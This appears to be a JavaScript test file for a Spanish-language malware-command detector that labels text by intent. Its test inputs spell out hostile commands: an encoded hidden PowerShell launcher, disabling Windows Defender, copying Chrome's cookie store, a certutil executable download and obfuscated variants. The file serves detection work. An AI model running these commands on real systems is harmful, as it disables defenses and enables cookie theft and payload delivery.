import assert from 'node:assert/strict'
import { describe, test } from 'node:test'
import { unir } from '../../eval/armarArchivos.js'
import { direccionesEn, leerOrdenes, textosDelBinario } from './ordenes.js'

const ids = (texto) => leerOrdenes(texto).map((orden) => orden.id)

describe('leerOrdenes', () => {
  test('dice qué intenta hacer, con palabras simples', () => {
    assert.deepEqual(ids('powershell -w hidden -enc aQBlAHgAIAAoAG4AZQB3AC0AbwBiAGoAZQBjAHQAIABuAGUAdAAuAHcAZQBiAGMA'), ['ejecuta', 'esconde'])
    assert.ok(ids('Set-MpPreference -DisableRealtimeMonitoring $true').includes('defensas'))
    assert.ok(ids('copy "%localappdata%\\Google\\Chrome\\User Data\\Default\\Network\\Cookies"').includes('roba'))
    assert.ok(ids('fetch("https://api.telegram.org/bot123:abc/sendMessage")').includes('bot'))
    assert.ok(ids('certutil -urlcache -f http://example.com/a.exe a.exe').includes('descarga'))
    assert.ok(ids('schtasks /create /tn x /tr y').includes('queda'))
  })

  test('no lo engañan los nombres partidos', () => {
    assert.ok(ids('CreateObject("WScr" & "ipt.Sh" & "ell")').includes('ejecuta'))
    assert.ok(ids('p^o^w^e^r^shell').includes('ejecuta'))
    assert.ok(ids('I`nvoke-W`ebRequest').includes('descarga'))
  })

  test('un texto común no tiene órdenes', () => {
    assert.deepEqual(ids('Hola Ana, te paso el resumen de la reunión. La shell de la torta va al horno.'), [])
    assert.deepEqual(ids('const total = precios.reduce((a, b) => a + b, 0)'), [])
  })
})

test('direccionesEn junta las direcciones y saltea las de los formatos', () => {
  const texto = 'xmlns="http://www.w3.org/2000/svg" ver http://example.com/a.exe, y https://example.org/b). http://example.com/a.exe'
  assert.deepEqual(direccionesEn(texto), ['http://example.com/a.exe', 'https://example.org/b'])
  assert.deepEqual(direccionesEn(null), [])
})

test('textosDelBinario encuentra texto común y de dos bytes por letra', () => {
  const ancho = Uint8Array.from([...'powershell'].flatMap((letra) => [letra.charCodeAt(0), 0]))
  const leido = textosDelBinario(unir(Uint8Array.of(1, 2, 3), 'cmd.exe /c', Uint8Array.of(0, 0, 0), ancho, Uint8Array.of(0, 9)))
  assert.match(leido, /cmd\.exe \/c/)
  assert.match(leido, /powershell/)
})
